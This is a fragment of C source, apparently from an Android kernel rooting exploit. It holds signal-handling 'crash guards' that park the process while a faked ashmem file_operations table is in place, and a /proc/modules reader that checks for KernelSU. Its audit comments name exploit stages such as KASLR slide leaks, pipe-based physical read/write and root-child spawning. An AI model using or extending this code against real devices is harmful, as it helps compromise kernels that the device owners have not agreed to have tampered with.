  if (!cfg_len_ok(len)) {
    errno = EINVAL;
    return -1;
  }
  return configfs_read_once(fd, target, data, len);
}

/* ---------------------------------------------------------------------------
 * AUDIT C-1/C-2/C-3 (2026-12-05, round 2): "never exit with a dirty kernel".
 *
 * pr_error() is `printf + exit(-1)` and never returns. The first fix round put
 * pr_error() in FRONT of the rollback on five paths, so the rollback was dead
 * code and the process exited with *ashmem_misc.fops still pointing at a page
 * that the kernel then recycled -> dangling file_operations -> PANIC_ON_OOPS.
 * The assembly confirmed it: `sleep(3600)` was not emitted at all.
 *
 * Invariant from here on: once the kernel may be in a state that only this
 * process can fix, we must NOT exit. We park. The operator reboots. A parked
 * process is irritating; a dangling fops table is a bricked phone.
 *
 * park_forever() is deliberately trivial: no malloc, no FILE*, no printf after
 * the first message, so it is safe from a signal handler and from any thread.
 * ------------------------------------------------------------------------- */
void park_forever(const char *why) {
  static volatile sig_atomic_t announced;
  if (!announced) {
    announced = 1;
    /* write(2) is async-signal-safe; dprintf is not. */
    const char *pre = "\n[!] PARKED — DO NOT CTRL-C. Reboot the device.\n[!] ";
    const char *post = "\n[!] Exiting now would leave the kernel with a "
                       "dangling pointer (panic on next use).\n";
    (void)!write(STDERR_FILENO, pre, strlen(pre));
    (void)!write(STDERR_FILENO, why, strlen(why));
    (void)!write(STDERR_FILENO, post, strlen(post));
    (void)fsync(STDERR_FILENO);
  }
  for (;;) {
    sleep(3600);
  }
}

/* ---------------------------------------------------------------------------
 * AUDIT C-4 (2026-12-05, round 2): the fake-fops window is tens of seconds
 * wide (pselect -> pipe physrw -> secureguard -> UMH). A SIGINT (Ctrl-C),
 * SIGTERM (the documented `timeout 115` wrapper), SIGHUP or SIGPIPE during it
 * kills the process exactly like the dead pr_error() paths above: the sprayed
 * page is freed while *misc.fops still points into it.
 *
 * We do not try to "clean up" from a handler (that would race the main flow).
 * We simply refuse to die: record the signal, then park until reboot.
 * ------------------------------------------------------------------------- */
static volatile sig_atomic_t g_fatal_signal;
/* AUDIT C-4 (round 2): guards are installed early but only ARMED once the
 * kernel may actually be dirty. Before that point the documented
 * `timeout 115` / Ctrl-C behaviour (kill the run) is preserved — parking a
 * clean process would only confuse the operator. */
static volatile sig_atomic_t g_guard_armed;

/*
 * AUDIT A-17 (round 25, 2026-12-12): the guard set was {SIGINT, SIGTERM, SIGHUP,
 * SIGPIPE, SIGQUIT} — i.e. only externally delivered signals. The signals a C
 * bug in this program would actually raise were missing: SIGSEGV, SIGBUS,
 * SIGABRT, SIGILL, SIGFPE. Parking on those is the whole point of the guard:
 * a NULL dereference inside the fake-fops window otherwise exits the process
 * and leaves *ashmem_misc.fops pointing at a page that is about to be freed.
 *
 * Two deliberate caveats:
 *  - The message is written with a compile-time length, not strlen(): a
 *    SIGSEGV handler must not touch memory it cannot trust, and the faulting
 *    context may have a corrupted stack.
 *  - A stack-overflow SIGSEGV cannot be caught without sigaltstack() and this
 *    payload does not install one, so that specific case still dies. Covering
 *    it would require reserving an alternate stack inside the preload
 *    constructor; that is noted in the audit report rather than done here
 *    because it changes memory layout for the whole exploit chain.
 */
#define FATAL_PARK_MSG \
  "\n[!] caught fatal signal while the kernel may be dirty — " \
  "parking instead of exiting.\n[!] Reboot the device.\n"

static void fatal_signal_handler(int sig) {
  g_fatal_signal = sig;
  if (!g_guard_armed) {
    /* AUDIT R42: kernel clean -> default disposition via raw syscalls only
     * (no memset, no libc raise); tgkill targets THIS thread (tgid+tid) so a
     * process-directed or thread-directed fatal signal kills us reliably. */
    struct sigaction sa;
    for (size_t i = 0; i < sizeof(sa) / sizeof(unsigned long); i++) {
      ((unsigned long *)&sa)[i] = 0;
    }
    sa.sa_handler = SIG_DFL;
    syscall(SYS_rt_sigaction, sig, &sa, NULL, sizeof(sa.sa_mask));
    syscall(SYS_tgkill, getpid(), syscall(SYS_gettid), sig);
    _exit(128 + sig);
  }
  (void)!write(STDERR_FILENO, FATAL_PARK_MSG, sizeof(FATAL_PARK_MSG) - 1);
  for (;;) {
    sleep(3600);
  }
}

/* AUDIT R42: static 64 KB alternate signal stack for SA_ONSTACK so stack-
 * overflow SIGSEGV handlers still run without touching a broken stack. */
static unsigned char g_crash_guard_altstack[64 * 1024];

void install_crash_guards(void) {
  static int done;
  if (done) {
    return;
  }
  done = 1;
  stack_t ss;
  ss.ss_sp = g_crash_guard_altstack;
  ss.ss_size = sizeof(g_crash_guard_altstack);
  ss.ss_flags = 0;
  if (sigaltstack(&ss, NULL) != 0) {
    pr_warning("install_crash_guards: sigaltstack failed errno=%d\n", errno);
  }
  struct sigaction sa;
  memset(&sa, 0, sizeof(sa));
  sa.sa_handler = fatal_signal_handler;
  sigemptyset(&sa.sa_mask);
  sa.sa_flags = SA_ONSTACK; /* deliberately no SA_RESTART: we trap and park */
  /*
   * AUDIT A-17 / R42: process-terminating signals generated by this program
   * itself are included on purpose, plus SIGALRM. configfs temporarily
   * installs cfg_alarm_nop (restoring sa_old on exit), so its own timeout
   * SIGALRM is unaffected while stray/watchdog SIGALRM outside configfs is
   * guarded like every other fatal signal.
   */
  const int sigs[] = {
      SIGINT,  SIGTERM, SIGHUP, SIGPIPE, SIGQUIT, /* external: operator/launcher */
      SIGSEGV, SIGBUS,  SIGABRT, SIGILL, SIGFPE,  /* internal: our own bug */
      SIGALRM, /* AUDIT R42 */
  };
  for (size_t i = 0; i < sizeof(sigs) / sizeof(sigs[0]); i++) {
    (void)sigaction(sigs[i], &sa, NULL);
  }
}

/*
 * AUDIT H-3 (round 30, 2026-12-27): the guard is no longer armed only right
 * before the *ashmem_misc.fops store. The FIRST destructive write is the
 * slide stage's pselect (GhostLock writeback into the boot_id render slot),
 * so slide_leak_kernel_base() arms it right after snapshotting the true
 * boot_id and before its first pselect write (slide.c). main.c arms it again
 * at aso_after_kaslr for the GHOSTLOCK_FORCE path, and before the FOPS_PI_ONLY
 * diagnostic's set_pselect_write_mode. From the first destructive write until
 * restore_real_fops_or_park() verifies the real table — OR until an early
 * return that never touched *misc.fops disarms it — the process must not die.
 *
 * Idempotent: the extra arm at aso_after_kaslr (after slide already armed it)
 * must not repeat the warning.
 */
void arm_kernel_dirty_guard(void) {
  if (g_guard_armed) {
    return;
  }
  g_guard_armed = 1;
  pr_warning("crash guard ARMED — fatal signals (incl. SIGSEGV/SIGBUS/SIGABRT) "
             "now park instead of exiting from the first destructive write "
             "(slide pselect) until misc.fops is verified restored or an "
             "early return disarms\n");
  fsync(STDERR_FILENO);
}

/*
 * Disarm call sites (round 32, CROSS-F4 — this replaces the round-30 claim
 * that disarm happens in "exactly two situations"):
 *  - in run_exploit() after restore_real_fops_or_park() returned with the real
 *    *misc.fops table verified, and on the early returns that follow a slide
 *    run or the FOPS_PI_ONLY diagnostic but never leave *misc.fops fake
 *    (SLIDE_ONLY, BOOT_ID_LEAK_ONLY, KASLR/page-prep misses, FOPS_DRYRUN, and
 *    the consumer-miss / FOPS_PI_ONLY paths after their verified restore);
 *  - in the child branch of clone_child() and clone_leak_child() (util.c) and
 *    of prepare_pipe_buffer_page() (pipe.c): they never touch the ashmem fops
 *    table and must die on SIGTERM instead of parking forever.
 *
 * NOT every forked child disarms. spawn_root_child() (root.c) and the slide
 * attempt child (slide.c) inherit g_guard_armed=1 and keep the fatal-signal
 * handler, so a SIGTERM/SIGSEGV there parks instead of exiting. The Swordfish
 * watcher child (umh_root.c) inherits it too, until its execve() resets the
 * dispositions; the magica_run()/late-load children are forked only from the
 * already-armed root child and exec as well. This is accepted: those children
 * do not race the parent's restore, and GHOSTLOCK_FOPS_SKIP_CFI=1 never calls
 * the root-child path at all. A child that does touch *misc.fops must not
 * disarm.
 *
 * Note: disarm never verifies the kernel state itself — callers must only
 * call it once *misc.fops is known real or was never written.
 */
void disarm_kernel_dirty_guard(void) {
  g_guard_armed = 0;
}

int crash_guard_signal(void) { return (int)g_fatal_signal; }

/* AUDIT R42: shared query helpers declared in common.h. */
int crash_guard_fatal_signal(void) { return (int)g_fatal_signal != 0; }
int crash_guard_is_armed(void) { return (int)g_guard_armed != 0; }

/*
 * AUDIT H-2/H-4 (round 2, 2026-12-05): "is module X loaded?" used a single
 * read(fd, buf, 8191) of /proc/modules. seq_file returns at most the requested
 * count, so on a device with many modules the list is TRUNCATED and a module
 * that sorts late is simply not found — a false "KSU is not loaded" that makes
 * a working exploit report ROOT 失败. (Measured on this SKU: /proc/modules is
 * ~50 KiB; "kernelsu" happens to be the first line today, which is luck, not a
 * guarantee.)
 *
 * Stream the whole file in chunks and match line-oriented, bounded so a wedged
 * seq_file cannot spin us forever.
 */
int proc_modules_has(const char *name) {
  if (!name || !name[0]) {
    return 0;
  }
  int fd = open("/proc/modules", O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    return 0;
  }
  const size_t kChunk = 8192;
  const size_t kMaxTotal = 1u << 20; /* 1 MiB ceiling */
  char buf[8192 + 1];
  size_t name_len = strlen(name);
  /* carry[0..carry_len) holds an unterminated line fragment */
  char carry[256];
  size_t carry_len = 0;
  size_t total = 0;
  int found = 0;
  int line_discard = 0; /* AUDIT R42: drop until '\n' once line is too long */
  carry[0] = '\0';

  while (!found && total < kMaxTotal) {
    ssize_t n = read(fd, buf, kChunk);
    if (n <= 0) {
      if (n < 0 && errno == EINTR) {
        continue;
      }
      break;
    }
    total += (size_t)n;
    size_t pos = 0;
    while (pos < (size_t)n && !found) {
      const char *nl = memchr(buf + pos, '\n', (size_t)n - pos);
      size_t seg_len = nl ? (size_t)(nl - (buf + pos)) : ((size_t)n - pos);
      if (nl) {
        /* AUDIT R42: match ONLY the first token (module name) exactly; no
         * strstr() substring fallback (avoids false positives). */
        if (!line_discard && carry_len + seg_len < sizeof(carry)) {
          memcpy(carry + carry_len, buf + pos, seg_len);
          carry_len += seg_len;
          carry[carry_len] = '\0';
          if (carry_len >= name_len &&
              strncmp(carry, name, name_len) == 0 &&
              (carry[name_len] == ' ' || carry[name_len] == '\t' ||
               carry[name_len] == '\0')) {
            found = 1;
          }
        }
        carry[0] = '\0';
        carry_len = 0;
        line_discard = 0;
        pos += seg_len + 1; /* past '\n' (loop back edge preserved) */
      } else {
        /* partial line at end of chunk: retain fragment for next read() */
        if (!line_discard) {
          if (carry_len + seg_len < sizeof(carry)) {
            memcpy(carry + carry_len, buf + pos, seg_len);
            carry_len += seg_len;
            carry[carry_len] = '\0';
          } else {
            /* overlong line: discard it entirely up to its newline */
            carry[0] = '\0';
            carry_len = 0;
            line_discard = 1;
          }
        }
        pos += seg_len;
      }
    }
  }
  close(fd);
  return found;
}
